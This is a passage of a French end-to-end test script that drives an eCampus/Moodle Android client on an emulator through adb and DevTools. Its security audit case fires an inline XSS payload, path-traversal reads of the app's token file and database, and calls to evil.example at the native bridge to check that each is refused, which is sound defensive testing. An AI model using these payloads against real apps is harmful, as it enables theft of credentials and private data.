// Cas difficiles sur l'émulateur : APK de test installé et connecté au faux eCampus (npm run mock + tunnels).
// node tools/e2e-emulator.mjs [cas...]   (tous par défaut, sauf redemarrage, maj, canaux, reel, moodle et moodlegros, à lancer seuls).
// Contre le Moodle de test : E2E_PKG=io.github.sphyserx.ecampus.moodle E2E_SITE=http://10.0.2.2:8789 E2E_ENV=<fichier du compte>
// node tools/e2e-emulator.mjs connexionui moodle moodlegros (Moodle remis à zéro avant). Affiche OK / ÉCHEC par vérification.
import { execFileSync } from 'node:child_process';
import { transformSync } from 'rolldown/experimental';
import { createHash } from 'node:crypto';
import { copyFileSync, mkdirSync, readFileSync, rmSync, statSync, writeFileSync } from 'node:fs';

const S = process.env.ADB_SERIAL || '127.0.0.1:5556';
const PKG = process.env.E2E_PKG || 'io.github.sphyserx.ecampus.test';
const MOCK = 'http://127.0.0.1:8788';
// Site de l'APK installé (vu par l'émulateur) et compte à saisir : faux eCampus par défaut, Moodle de test avec E2E_SITE et
// E2E_ENV (fichier MOODLE_USER / MOODLE_PASS, hors dépôt).
const SITE = process.env.E2E_SITE || 'http://10.0.2.2:8788';
const ACCOUNT = process.env.E2E_ENV
  ? Object.fromEntries(readFileSync(process.env.E2E_ENV, 'utf8').split('\n').filter((l) => l.includes('=')).map((l) => [l.slice(0, l.indexOf('=')), l.slice(l.indexOf('=') + 1)]))
  : { MOODLE_USER: 'etudiant', MOODLE_PASS: 'mot-de-passe-fictif' };
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const adb = (...a) => execFileSync('adb', ['-s', S, ...a], { encoding: 'utf8' });
// Version d'Android de l'émulateur : certaines commandes de test n'existent pas avant Android 9 (mode avion par
// `cmd connectivity`, `cmd alarm set-timezone`) ou avant Android 12 et 13 (alarmes exactes, permission des notifications).
const SDK = Number(adb('shell', 'getprop', 'ro.build.version.sdk').trim());
const tryAdb = (...a) => { try { return adb(...a); } catch { return ''; } };
// Mode avion de tout l'émulateur (jamais sur un vrai téléphone). Avant Android 9 : réglage plus annonce (adb root).
function airplane(on) {
  if (SDK >= 28) adb('shell', 'cmd', 'connectivity', 'airplane-mode', on ? 'enable' : 'disable');
  else adb('shell', `settings put global airplane_mode_on ${on ? 1 : 0} && am broadcast -a android.intent.action.AIRPLANE_MODE --ez state ${on}`);
}
function setTimezone(tz) {
  if (SDK >= 31) adb('shell', 'cmd', 'alarm', 'set-timezone', tz);
  else adb('shell', `service call alarm 3 s16 ${tz}`);
}
// Activité au premier plan (« topResumedActivity » à partir d'Android 10, « mResumedActivity » avant).
const topActivity = () => adb('shell', 'dumpsys', 'activity', 'activities').split('\n').find((x) => /topResumedActivity|mResumedActivity/.test(x)) ?? '';
let fails = 0;
const check = (label, ok, seen) => { console.log(`${ok ? 'OK   ' : 'ÉCHEC'}  ${label}${ok ? '' : ` : ${seen}`}`); if (!ok) fails++; };

// Page DevTools de la WebView dont l'adresse vérifie `match` : appli (https://localhost) ou fenêtre de connexion.
async function devtools(match, tries = 1) {
  const pid = adb('shell', 'pidof', PKG).trim();
  adb('forward', 'tcp:9222', `localabstract:webview_devtools_remote_${pid}`);
  let t;
  for (let i = 0; i < tries && !t; i++) {
    if (i) await sleep(1000);
    t = (await (await fetch('http://127.0.0.1:9222/json')).json()).find((x) => x.type === 'page' && match(x.url));
  }
  if (!t) throw new Error('page DevTools introuvable');
  const ws = new WebSocket(t.webSocketDebuggerUrl);
  await new Promise((r, j) => { ws.onopen = r; ws.onerror = j; });
  let id = 0; const wait = new Map();
  ws.onmessage = (m) => { const d = JSON.parse(m.data); wait.get(d.id)?.(d); };
  // 120 s au plus par commande (une synchro complète attendue par fetch("/api/sync") en prend jusqu'à une minute) :
  // une page détruite (appli fermée) ne bloque pas la batterie.
  const send = (method, params) => new Promise((r, j) => {
    const i = ++id;
    const timer = setTimeout(() => { wait.delete(i); j(new Error(`DevTools : pas de réponse à ${method}`)); }, 120000);
    wait.set(i, (d) => { clearTimeout(timer); r(d); });
    ws.send(JSON.stringify({ id: i, method, params }));
  });
  // Expressions ramenées à la syntaxe de la WebView la plus ancienne prise en charge (Chrome 69, Android 8.0).
  const js = (expression) => send('Runtime.evaluate', { expression: transformSync('e2e.js', expression, { target: 'chrome69' }).code, awaitPromise: true, returnByValue: true }).then((d) => d.result?.result?.value);
  // Clic comme un doigt : l'élément (trouvé par une expression JS) est amené à l'écran, puis la WebView reçoit un vrai
  // appui et relâchement à son centre (évènements de confiance, pas element.click()). Rend false si l'élément manque.
  const tap = async (find) => {
    // Centre du premier rectangle non vide : un lien coupé sur deux lignes a un rectangle englobant dont le centre est vide.
    // Le point doit tomber sur l'élément lui-même (pas pendant l'animation d'entrée d'un écran, plus longue sur un
    // émulateur lent) : attendu 5 s au plus, comme un doigt attend que l'écran soit en place.
    const locate = `(()=>{const e=(${find}); if(!e) return null; e.scrollIntoView({block:"center"}); const q=[...e.getClientRects()].find(r=>r.width>0&&r.height>0)??e.getBoundingClientRect(); const x=q.x+q.width/2, y=q.y+q.height/2, hit=document.elementFromPoint(x,y); return {x,y,on:!!hit&&(hit===e||e.contains(hit))}})()`;
    let at = await js(locate);
    for (let i = 0; i < 20 && at && !at.on; i++) { await sleep(250); at = await js(locate); }
    if (!at || !at.on) return false;
    for (const type of ['mousePressed', 'mouseReleased']) await send('Input.dispatchMouseEvent', { type, x: at.x, y: at.y, button: 'left', clickCount: 1 });
    return true;
  };
  // Saisie au clavier dans le champ touché (texte inséré comme par le clavier Android).
  // Si la WebView (Chrome 69, Android 8) ignore Input.insertText, la valeur est posée puis annoncée par un évènement
  // « input », comme après une frappe (le clavier Android corrigerait un lien ou un mot de passe).
  const type = async (find, text) => {
    const ok = await tap(find);
    if (!ok) return false;
    await send('Input.insertText', { text });
    if ((await js(`(${find}).value`)) !== text) {
      await js(`(()=>{const e=(${find}); e.value=${JSON.stringify(text)}; e.dispatchEvent(new Event("input",{bubbles:true}))})()`);
    }
    return (await js(`(${find}).value`)) === text;
  };
  // Attend qu'un élément existe (page en cours de chargement), `ms` au plus.
  const until = async (find, ms = 15000) => { for (const t0 = Date.now(); Date.now() - t0 < ms; await sleep(500)) if (await js(`!!(${find})`).catch(() => false)) return true; return false; };
  return { js, send, tap, type, until, close: () => ws.close() };
}
const page = () => devtools((u) => u.startsWith('https://localhost'), 10);
const button = (re) => `[...document.querySelectorAll("button")].find(b=>${re}.test(b.textContent.trim()) && !b.disabled)`;
// Écran Android hors de la WebView (sélecteur DocumentsUI, installateur) : noeuds d'uiautomator, appuis par adb.
function uiNodes() {
  // uiautomator n'écrit rien quand l'écran ne se stabilise pas (« could not get idle state », Android 8 lent), sans échouer :
  // fichier effacé avant chaque essai, cinq essais au plus.
  let xml = '';
  for (let i = 0; i < 5 && !xml.includes('<hierarchy'); i++) {
    if (i) adb('shell', 'sleep', '1');
    tryAdb('shell', 'rm', '-f', '/sdcard/ui.xml');
    tryAdb('shell', 'uiautomator', 'dump', '/sdcard/ui.xml');
    xml = tryAdb('shell', 'cat', '/sdcard/ui.xml');
  }
  if (!xml.includes('<hierarchy')) throw new Error('capture uiautomator impossible');
  const attr = (n, k) => (n.match(new RegExp(` ${k}="([^"]*)"`)) ?? [])[1] ?? '';
  // Entités XML, numériques comprises (uiautomator écrit les emoji en paires de substitution : &#55357;&#56538;).
  const dec = (t) => t.replace(/&#x([0-9a-f]+);/gi, (_, h) => String.fromCharCode(parseInt(h, 16))).replace(/&#(\d+);/g, (_, d) => String.fromCharCode(Number(d)))
    .replace(/&apos;/g, "'").replace(/&quot;/g, '"').replace(/&lt;/g, '<').replace(/&gt;/g, '>').replace(/&amp;/g, '&');
  return [...xml.matchAll(/<node [^>]*>/g)].map(([n]) => {
    const b = attr(n, 'bounds').match(/\d+/g)?.map(Number) ?? [0, 0, 0, 0];
    return { text: dec(attr(n, 'text')), id: attr(n, 'resource-id'), desc: dec(attr(n, 'content-desc')), pkg: attr(n, 'package'), x: (b[0] + b[2]) >> 1, y: (b[1] + b[3]) >> 1, bottom: b[3] };
  });
}
// Trois captures au moins : sous charge, une seule peut dépasser `ms` et ne montrer qu'une partie de l'écran.
async function waitUi(pred, ms = 15000) {
  for (let i = 0, t0 = Date.now(); i < 3 || Date.now() - t0 < ms; i++, await sleep(700)) { const n = uiNodes().find(pred); if (n) return n; }
  return null;
}
const tapAt = (n, long = false) => (long ? adb('shell', 'input', 'swipe', String(n.x), String(n.y), String(n.x), String(n.y), '900') : adb('shell', 'input', 'tap', String(n.x), String(n.y)));
// Choix de fichiers dans DocumentsUI : appui long sur le premier (mode sélection), appui sur les autres, puis « Select ».
// Un fichier hors de l'écran est cherché en faisant défiler la liste. En cas d'échec, le sélecteur est fermé (Retour).
// uiautomator retire les caractères hors du plan de base (emoji) des textes qu'il relève : comparaison sans eux.
const bmp = (t) => t.replace(/[\uD800-\uDBFF][\uDC00-\uDFFF]/g, '');
// Fichiers cochés, d'après le titre de la barre de sélection (« 2 selected »).
const picked = (nodes) => Number(nodes.find((x) => x.pkg.includes('documentsui') && /selected|sélectionné/i.test(x.text))?.text.match(/\d+/)?.[0] ?? 0);
async function findInPicker(name) {
  // La liste défile sous la barre du haut : un nom relevé derrière elle n'est pas touchable (l'appui irait à « Select »).
  const seen = (x, _, all) => x.pkg.includes('documentsui') && (x.text === name || x.text === bmp(name))
    && x.y > Math.max(0, ...all.filter((b) => /documentsui:id\/(toolbar|action_mode_bar)$/.test(b.id)).map((b) => b.bottom));
  let n = await waitUi(seen, 8000);
  for (let i = 0; i < 6 && !n; i++) {
    adb('shell', 'input', 'swipe', '540', '1800', '540', '700', '400');
    await sleep(800);
    n = uiNodes().find(seen);
  }
  for (let i = 0; i < 6 && !n; i++) {
    adb('shell', 'input', 'swipe', '540', '700', '540', '1800', '400');
    await sleep(800);
    n = uiNodes().find(seen);
  }
  // Pas dans la vue ouverte : les autres emplacements, par le menu (« Récents » montre les noms à emoji, que uiautomator
  // ne relève pas dans Téléchargements ; Téléchargements montre les images, absentes de « Récents »).
  for (const place of [/^(recent|récents)$/i, /^(downloads|téléchargements)$/i]) {
    if (n) break;
    const roots = uiNodes().find((x) => x.pkg.includes('documentsui') && /^(show roots|afficher les racines)$/i.test(x.desc));
    if (!roots) break;
    tapAt(roots);
    const target = await waitUi((x) => x.pkg.includes('documentsui') && place.test(x.text) && x.id.endsWith('title'), 5000)
      ?? await waitUi((x) => x.pkg.includes('documentsui') && place.test(x.text), 2000);
    if (!target) { adb('shell', 'input', 'keyevent', 'KEYCODE_BACK'); continue; }
    tapAt(target); await sleep(1500);
    n = await waitUi(seen, 4000);
    for (let i = 0; i < 6 && !n; i++) { adb('shell', 'input', 'swipe', '540', '1800', '540', '700', '400'); await sleep(800); n = uiNodes().find(seen); }
  }
  return n;
}
async function pickInDocumentsUI(names) {
  const fail = (why) => { adb('shell', 'input', 'keyevent', 'KEYCODE_BACK'); return why; };
  const first = await findInPicker(names[0]);
  if (!first) {
    if (process.env.E2E_DEBUG) console.log('       sélecteur :', JSON.stringify(uiNodes().filter((x) => x.text || x.desc).map((x) => `${x.pkg}:${x.text || x.desc}`).slice(0, 30)));
    return fail(`fichier « ${names[0]} » absent du sélecteur`);
  }
  if (names.length === 1) { tapAt(first); return null; }
  // Chaque appui doit cocher un fichier de plus (15 s au plus) avant le suivant ; il n'est jamais refait.
  const checked = async (count, name) => {
    let n = 0;
    await waitUi((x, _, all) => (n = picked(all)) === count);
    if (process.env.E2E_DEBUG) console.log(`       appui sur ${name} : ${n} coché(s) ; ${topActivity().trim().split(' ').pop()}`);
    return n === count ? null : `« ${name} » touché : ${n} fichier(s) coché(s) au lieu de ${count}`;
  };
  tapAt(first, true);
  let wrong = await checked(1, names[0]);
  if (wrong) return fail(wrong);
  for (const [i, name] of names.slice(1).entries()) {
    const n = await findInPicker(name);
    if (!n) {
      if (process.env.E2E_DEBUG) console.log('       sélecteur :', JSON.stringify(uiNodes().filter((x) => x.pkg.includes('documentsui') && /#1/.test(x.text)).map((x) => [...x.text].map((c) => c.codePointAt(0).toString(16)).join(' '))), [...bmp(name)].map((c) => c.codePointAt(0).toString(16)).join(' '));
      return fail(`fichier « ${name} » absent du sélecteur`);
    }
    tapAt(n);
    wrong = await checked(i + 2, name);
    if (wrong) return fail(wrong);
  }
  // Une capture uiautomator prend 1,5 à 3 s (plus les nouveaux essais pendant une animation) : 15 s pour voir le bouton.
  const ok = await waitUi((n) => n.pkg.includes('documentsui') && /^(select|sélectionner|ouvrir|open)$/i.test(n.text), 15000);
  if (!ok) {
    if (process.env.E2E_DEBUG) console.log('       sélecteur :', JSON.stringify(uiNodes().filter((x) => x.text || x.desc).map((x) => `${x.pkg}:${x.text || x.desc}`).slice(0, 40)));
    return fail('bouton « Select » introuvable');
  }
  tapAt(ok);
  return null;
}
// Fichiers posés à la racine de Téléchargements (visibles dans « Récents » comme dans « Téléchargements », où que le
// sélecteur se rouvre), puis indexés pour apparaître dans le sélecteur. Les fichiers d'un passage précédent sont retirés.
const pushed = new Set();
function pushDownloads(files) {
  const dir = `${process.env.TMPDIR || '/tmp'}/e2e-pieges-${process.pid}`;
  rmSync(dir, { recursive: true, force: true }); mkdirSync(dir, { recursive: true });
  for (const name of new Set([...pushed, ...Object.keys(files)])) execFileSync('adb', ['-s', S, 'shell', `rm -f '/sdcard/Download/${name.replace(/'/g, "'\\''")}'`], { stdio: 'ignore' });
  for (const [name, text] of Object.entries(files)) { writeFileSync(`${dir}/${name}`, text); execFileSync('adb', ['-s', S, 'push', `${dir}/${name}`, '/sdcard/Download/'], { stdio: 'ignore' }); pushed.add(name); }
  rmSync(dir, { recursive: true, force: true });
  scanDownloads(Object.keys(files));
}
// Indexation des fichiers posés (sinon absents du sélecteur) : scan_volume à partir d'Android 10, annonce fichier par
// fichier avant.
function scanDownloads(names) {
  if (SDK >= 29) adb('shell', 'content', 'call', '--uri', 'content://media', '--method', 'scan_volume', '--arg', 'external_primary');
  // Adresse entièrement encodée (apostrophes et parenthèses comprises) : adb shell recolle les arguments pour un shell.
  else for (const name of names) adb('shell', 'am', 'broadcast', '-a', 'android.intent.action.MEDIA_SCANNER_SCAN_FILE', '-d', `file:///sdcard/Download/${encodeURIComponent(name).replace(/[!'()*]/g, (c) => `%${c.charCodeAt(0).toString(16)}`)}`);
}
// Android 17 : joindre 10.0.2.2 (faux eCampus, Moodle de test) demande la permission « réseau local », accordée ici
// une fois pour toutes à l'APK de test (sans effet avant Android 17).
let localNetwork = false;
const noticeOpen = '!!document.querySelector("dialog[aria-label=\\"Avant de commencer\\"][open]")';
async function launch(waitMs = 6000, { keepNotice = false } = {}) {
  if (!localNetwork) { try { adb('shell', 'pm', 'grant', PKG, 'android.permission.ACCESS_LOCAL_NETWORK'); } catch { /* Android < 17 */ } localNetwork = true; }
  adb('shell', 'am', 'force-stop', PKG);
  const t0 = Date.now();
  adb('shell', 'am', 'start', '-W', '-n', `${PKG}/io.github.sphyserx.ecampus.MainActivity`);
  await sleep(waitMs);
  const p = await page();
  // Avertissement du premier lancement : lu une fois, il ne doit plus revenir (voir le cas « avertissement »).
  if (!keepNotice && await p.js(noticeOpen)) { await p.tap(button('/^J.ai compris$/')); await sleep(1500); }
  // Nouveautés d'une version tout juste installée : refermées (voir le cas « messages »).
  if (!keepNotice && await p.js('!!document.querySelector("dialog[aria-label=\\"Nouveautés\\"][open]")')) { await p.tap(button('/^Continuer$/')); await sleep(1000); }
  return { ...p, started: Date.now() - t0 };
}
const overview = 'fetch("/api/overview").then(r=>r.json()).then(o=>({n:o.assignments.length,running:o.sync.running,error:o.sync.error,finished:o.sync.finished}))';
// Attend la fin d'une synchro en cours (au plus `max` ms), et rend l'état.
async function settled(p, max = 60000) {
  for (const t0 = Date.now(); Date.now() - t0 < max; await sleep(1000)) { const o = await p.js(overview); if (o && !o.running) return o; }
  return p.js(overview);
}
// Synchro lancée puis attendue par sondage (une synchro complète dépasse une minute sur un émulateur lent) : 3 min au plus.
async function syncNow(p) { await p.js('fetch("/api/sync",{method:"POST"}); true'); await sleep(1500); return settled(p, 180000); }
const timed = async (p, expr) => { const t0 = Date.now(); const v = await p.js(expr); return [v, Date.now() - t0]; };

// Capture de l'écran du téléphone dans E2E_SHOTS (rien sans ce dossier).
const shot = (name) => { if (process.env.E2E_SHOTS) writeFileSync(`${process.env.E2E_SHOTS}/${name}.png`, execFileSync('adb', ['-s', S, 'exec-out', 'screencap', '-p'], { maxBuffer: 64e6 })); };
const alarms = () => adb('shell', 'dumpsys', 'alarm').split('\n').filter((l) => /Alarm\{/.test(l) && l.includes(PKG) && /RTC/.test(l)).length;
// Page de la WebView de connexion (LoginActivity) : même processus, autre page DevTools.
const loginPage = (site = 'http://10.0.2.2:8788') => devtools((u) => u.startsWith(site), 20);
// Premier élément visible : les écrans non affichés (onglets voisins) restent dans le DOM.
// Premier élément visible dont le centre est dans la largeur de l'écran : les onglets voisins, posés à côté, restent
// dans le DOM.
const sel = (css) => `[...document.querySelectorAll(${JSON.stringify(css)})].find(e=>{const r=e.getBoundingClientRect(); const c=r.left+r.width/2; return r.width>0 && c>=0 && c<=innerWidth})`;
// Réglages ouverts par l'icône de l'écran affiché ; vrai seulement si la feuille est bien ouverte.
async function openSettings(p) {
  await p.tap(sel('button[aria-label="Réglages"]'));
  const open = await p.until('document.querySelector("dialog[aria-label=\\"Réglages\\"][open]")', 5000);
  // La feuille glisse depuis le bas : un appui pendant l'animation tomberait à côté.
  await sleep(1200);
  return open;
}

// ---- Partage depuis une autre appli et widget d'écran d'accueil (activités de test de l'APK de debug).
const startActivity = (name, ...extras) => adb('shell', 'am', 'start', '-n', `${PKG}/io.github.sphyserx.ecampus.${name}`, ...extras);
// Copies d'un partage gardées sur le téléphone (vide : aucune).
const sharedCopies = () => tryAdb('shell', `run-as ${PKG} ls files/partage`).split(/\s+/).filter((x) => /^[0-9a-f-]{36}$/.test(x));
const shareSheet = 'document.querySelector("dialog[aria-label=\\"Ajouter à un devoir\\"][open]")';
const sheetText = (p) => p.js(`${shareSheet}?.innerText ?? ""`);
// « Partager » depuis une autre appli : fichiers choisis dans le sélecteur d'Android, envoyés à ShareActivity.
async function shareFiles(names) {
  startActivity('ShareTestActivity');
  const err = await pickInDocumentsUI(names);
  await sleep(2500);
  return err;
}
// Feuille fermée et dépôt préparé abandonné.
async function closeShare(p, id) {
  if (await p.js(`!!${shareSheet}`)) await p.tap(`${shareSheet}.querySelector(".tbtn")`);
  if (id) await p.js(`fetch("/api/assignments/${id}/deposit",{method:"DELETE"})`);
  await sleep(800);
}
const mockSaved = async () => (await (await fetch(`${MOCK}/__stats`)).json()).saved;
// Textes et descriptions lues par le lecteur d'écran du widget posé.
const widgetNodes = () => uiNodes().filter((n) => n.pkg === PKG && (n.text || n.desc));
async function placeWidget(width, height) {
  adb('shell', 'appwidget', 'grantbind', '--package', PKG, '--user', '0');
  // Tâche vidée (NEW_TASK, CLEAR_TASK) : une activité déjà là ne relirait pas la taille.
  startActivity('WidgetHostActivity', '-f', '0x10008000', '--ei', 'width', String(width), '--ei', 'height', String(height));
  await sleep(2500);
}
const removeWidget = () => { startActivity('WidgetHostActivity', '-f', '0x10008000', '--ez', 'remove', 'true'); };
// Widget dessiné par l'activité d'essai dans une image (l'image système « atd » n'affiche rien) : E2E_SHOTS/<nom>.png.
async function widgetShot(name) {
  if (!process.env.E2E_SHOTS) return;
  startActivity('WidgetHostActivity', '--activity-reorder-to-front', '--ez', 'shot', 'true'); await sleep(1500);
  writeFileSync(`${process.env.E2E_SHOTS}/${name}.png`, execFileSync('adb', ['-s', S, 'exec-out', 'run-as', PKG, 'cat', 'files/essai.png'], { maxBuffer: 64e6 }));
}
const showWidget = async () => { startActivity('WidgetHostActivity', '--activity-reorder-to-front'); await sleep(1500); };
// Prochaines échéances d'après l'appli, par la règle de la carte du haut : ce que le widget doit montrer.
const nextTitles = `fetch("/api/overview").then(r=>r.json()).then(o=>{const now=Date.now()/1000;
  return [...o.assignments,...o.quizzes,...o.personal].filter(a=>a.state!=="rendu"&&a.state!=="fait"&&!a.old&&a.duedate>=now)
    .sort((a,b)=>a.duedate-b.duedate).slice(0,3).map(a=>a.name)})`;

// Dépôt par l'interface sur l'écran ouvert : « Ajouter des fichiers », choix dans DocumentsUI, puis « Envoyer… » et la
// feuille. Rend { sheet, result, problems } ; confirm = false s'arrête à la feuille (bouton de confirmation non touché).
async function uiDeposit(p, names, { confirm = true } = {}) {
  if (names.length) {
    if (!(await p.tap(button('/^Ajouter des fichiers$/')))) return { error: 'bouton « Ajouter des fichiers » absent' };
    const err = await pickInDocumentsUI(names);
    if (err) return { error: err };
    for (let i = 0; i < 30; i++) { await sleep(500); if ((await p.js('document.querySelectorAll(".file.new").length')) >= names.length) break; }
  }
  if (!(await p.tap(button('/^Envoyer( en brouillon)?$/')))) return { error: 'bouton « Envoyer » absent', page: await p.js('document.querySelector(".deposit")?.innerText ?? ""') };
  let sheet = '';
  for (let i = 0; i < 40 && !/(Confirmer le dépôt|Enregistrer)$/m.test(sheet); i++) { await sleep(500); sheet = await p.js('document.querySelector("dialog.sheet[open]")?.innerText ?? ""'); }
  const problems = await p.js('[...document.querySelectorAll("dialog.sheet[open] .problem")].map(e=>e.textContent)');
  if (!confirm) return { sheet, problems };
  if (!(await p.tap(button('/^(Confirmer le dépôt|Enregistrer)$/')))) return { sheet, problems, error: 'confirmation impossible (bouton désactivé)' };
  let result = '';
  for (let i = 0; i < 120 && !result; i++) { await sleep(500); result = await p.js('document.querySelector(".okbox")?.innerText ?? document.querySelector(".deposit .problem")?.innerText ?? ""'); }
  return { sheet, problems, result };
}
// Écran d'un devoir ouvert, puis attendu (20 s au plus : rendu lent sur les anciennes versions d'Android).
async function openAssignment(p, id) {
  await p.js('location.hash="#/"'); await sleep(400); await p.js(`location.hash="#/a/${id}"`);
  await p.until('[...document.querySelectorAll("article.detail")].some(a=>a.querySelector(".deposit, .prose"))', 20000);
  await sleep(500);
}
// ---- Mise à jour hors Play Store : dossiers servis par le faux eCampus (canal stable, et « -dev » pour le canal dev).
const updateDir = (channel = 'stable') => `${process.env.MOCK_UPDATE_DIR || `${process.env.HOME}/build/ecampus-mobile/update-test`}${channel === 'dev' ? '-dev' : ''}`;
function publishApk(dir, apk, manifest) {
  mkdirSync(dir, { recursive: true });
  copyFileSync(apk, `${dir}/ecampus-test.apk`);
  writeFileSync(`${dir}/update.json`, JSON.stringify({ apk: 'ecampus-test.apk', sha256: createHash('sha256').update(readFileSync(apk)).digest('hex'), size: statSync(apk).size, notes: 'Essai', ...manifest }));
}
// Même APK signé par une clé jetable.
function resign(apk, dir) {
  const other = `${dir}/autre-cle`;
  mkdirSync(other, { recursive: true });
  execFileSync('keytool', ['-genkeypair', '-keystore', `${other}/k.jks`, '-storepass', 'essai-e2e', '-keypass', 'essai-e2e', '-alias', 'x', '-keyalg', 'RSA', '-keysize', '2048', '-validity', '1', '-dname', 'CN=Autre'], { stdio: 'ignore' });
  execFileSync(`${process.env.ANDROID_HOME}/build-tools/37.0.0/apksigner`, ['sign', '--ks', `${other}/k.jks`, '--ks-pass', 'pass:essai-e2e', '--out', `${other}/autre.apk`, apk], { stdio: 'ignore' });
  return `${other}/autre.apk`;
}
async function installerOpen() {
  for (let i = 0; i < 40; i++) { await sleep(1000); if (/packageinstaller/i.test(topActivity())) return true; }
  return false;
}
// Touche « Mettre à jour » / « Update » dans l'installateur, puis attend que cette version soit installée.
async function confirmInstall(code) {
  const btn = await waitUi((n) => /^(mettre à jour|update|installer|install)$/i.test(n.text));
  if (!btn) return false;
  tapAt(btn);
  for (let i = 0; i < 30; i++) { await sleep(1000); if (new RegExp(`versionCode=${code}\\b`).test(adb('shell', 'dumpsys', 'package', PKG))) return true; }
  return false;
}

const CASES = {
  async connexion() {
    console.log('== Déconnexion puis connexion complète (WebView native, faux CAS)');
    let p = await launch(); await settled(p);
    await p.js('fetch("/api/auth/logout",{method:"POST"})');
    const empty = await p.js(overview);
    check('déconnexion : tout effacé', empty.n === 0 && !empty.finished, JSON.stringify(empty));
    p.js('fetch("/api/token/login",{method:"POST"}).then(r=>r.json()).then(j=>window.__login=j)');
    // Chaque page est attendue avant d'y agir, puis la réponse de l'appli : la durée dépend de la charge de l'émulateur.
    let l = await loginPage();
    const idp = '[...document.links].find(a=>/Versailles/.test(a.textContent))';
    check('page de choix de l\'établissement affichée', await l.until(`document.readyState==="complete" && ${idp}`, 30000), 'absente');
    await l.js(`${idp}.click()`);
    check('page du CAS affichée', await l.until('location.pathname.startsWith("/cas/") && document.readyState==="complete" && document.forms[0]?.password', 30000), 'absente');
    l.close();
    l = await loginPage();
    await l.js('(()=>{const f=document.forms[0]; f.username.value="etudiant"; f.password.value="mot-de-passe-fictif"; f.dispatchEvent(new Event("input")); f.querySelector("button").click()})()'); l.close();
    await p.until('window.__login', 60000);
    const res = await p.js('window.__login');
    check(`connexion acceptée (${JSON.stringify(res)})`, res?.ok === true, JSON.stringify(res));
    const o = await settled(p);
    check(`synchro après connexion (${o.n} devoirs)`, o.n > 0 && !o.error, JSON.stringify(o));
    p.close();
  },
  async audit() {
    console.log('== Audit : contenu hostile et appels malveillants au pont natif');
    await fetch(`${MOCK}/__evil?on=1`);
    try {
      let p = await launch(); await settled(p);
      await syncNow(p);
      await p.js('window.__pwned=undefined; window.__csp=0; document.addEventListener("securitypolicyviolation",()=>window.__csp++)');
      await openAssignment(p, 1010);
      // Écran du devoir rendu plus lentement sur les anciennes versions d'Android : attendu 15 s au plus.
      const shown = await p.until('[...document.querySelectorAll(".detail .prose")].some(e=>e.textContent.includes("Consigne piégée"))', 15000);
      await p.js('location.hash="#/news"');
      // L'écran Annonces charge sa liste après le changement d'onglet : on attend qu'elle soit là (6 s au plus).
      let r = null;
      for (let i = 0; i < 12; i++) { await sleep(500); r = await p.js('({pwned: window.__pwned ?? null, annonce: document.body.innerText.includes("Consigne piégée")})'); if (r.annonce) break; }
      check(`consigne et annonce piégées à l'écran sans rien exécuter (affichée : ${shown}, ${JSON.stringify(r)})`, shown === true && r.annonce === true && r.pwned === null, JSON.stringify({ shown, ...r }));
      // Deuxième ligne : un gestionnaire inline qui aurait échappé au nettoyage est bloqué par la CSP de la page.
      await p.js('window.__csp=0; document.body.insertAdjacentHTML("beforeend","<img src=x onerror=\\"window.__pwned=\'csp\'\\">")');
      await sleep(1500);
      const csp = await p.js('({pwned: window.__pwned ?? null, violations: window.__csp})');
      check(`CSP : gestionnaire inline injecté bloqué (${JSON.stringify(csp)})`, csp.pwned === null && csp.violations > 0, JSON.stringify(csp));
      const tracker = await p.js('[...document.images].some(i=>/tracker/.test(i.src))');
      check('aucune image externe (pistage) chargée', tracker === false, String(tracker));
      // Défense en profondeur : même si un script passait, voici ce qu'il obtiendrait du pont natif.
      const attempts = {
        'openFile hors du dossier': 'Capacitor.Plugins.Ecampus.openFile({path:"fichiers/../shared_prefs/ecampus_secure.xml",name:"x"})',
        'download vers les préférences': 'Capacitor.Plugins.Ecampus.download({url:"http://10.0.2.2:8788/pluginfile.php/1/x",path:"depots/../shared_prefs/vol.xml"})',
        'upload de la base': 'Capacitor.Plugins.Ecampus.upload({path:"fichiers/../databases/ecampusSQLite.db",name:"db",itemid:0})',
        'jeton lié à un autre site': 'Capacitor.Plugins.Ecampus.setToken({token:"0123456789abcdef0123456789abcdef",site:"https://evil.example"})',
        'appel web service vers un autre site': 'Capacitor.Plugins.Ecampus.ws({site:"https://evil.example",wsfunction:"core_webservice_get_site_info",params:{},timeoutMs:3000})',
        'connexion sur une fausse page': 'Capacitor.Plugins.Ecampus.login({url:"https://evil.example/admin/tool/mobile/launch.php?x=1"})',
        'intent vers une autre appli': 'Capacitor.Plugins.Ecampus.openExternal({url:"intent://x#Intent;package=com.evil;end"})',
        'ouverture d\'un fichier local': 'Capacitor.Plugins.Ecampus.openExternal({url:"file:///data/data/io.github.sphyserx.ecampus.test/shared_prefs/ecampus_secure.xml"})',
        'téléchargement hors eCampus': 'Capacitor.Plugins.Ecampus.download({url:"https://evil.example/pluginfile.php/1/x",path:"fichiers/x"})',
      };
      for (const [label, call] of Object.entries(attempts)) {
        const out = await p.js(`${call}.then(()=>"ACCEPTÉ",e=>"refusé ("+(e.code||e.message)+")")`);
        check(`pont natif : ${label} → ${out}`, out.startsWith('refusé'), out);
      }
      const ex = await p.js('fetch("https://evil.example/").then(r=>r.status,e=>"bloqué")');
      check(`fetch vers un autre site → ${ex}`, ex === 403 || ex === 'bloqué', String(ex));
      const xhr = await p.js('new Promise(r=>{const x=new XMLHttpRequest();x.onload=()=>r("PASSÉ");x.onerror=()=>r("bloqué");try{x.open("GET","https://evil.example/");x.send()}catch(e){r("bloqué")}})');
      check(`XMLHttpRequest vers un autre site → ${xhr}`, xhr === 'bloqué', xhr);
      // Partage forgé par une autre appli : les fichiers privés de l'appli ne sont jamais lus ni copiés.
      const forged = {
        'file:// vers le jeton': `file:///data/data/${PKG}/shared_prefs/ecampus_secure.xml`,
        'fournisseur de l\'appli': `content://${PKG}.fileprovider/fichiers/x`,
        'fournisseur de l\'appli, avec utilisateur': `content://0@${PKG}.fileprovider/maj/x`,
        'adresse http': 'https://evil.example/x.pdf',
      };
      for (const [label, uri] of Object.entries(forged)) {
        startActivity('ShareActivity', '-a', 'android.intent.action.SEND', '-t', 'application/pdf', '--eu', 'android.intent.extra.STREAM', uri);
        await sleep(2500);
        const text = await sheetText(p);
        check(`partage forgé : ${label} refusé`, /Impossible de lire/.test(text) && sharedCopies().length === 0, `${text} ; ${sharedCopies()}`);
        await closeShare(p);
      }
      // Rien d'autre que les fichiers joints n'est lu de l'intention : ni route, ni autre action.
      await p.js('location.hash="#/"');
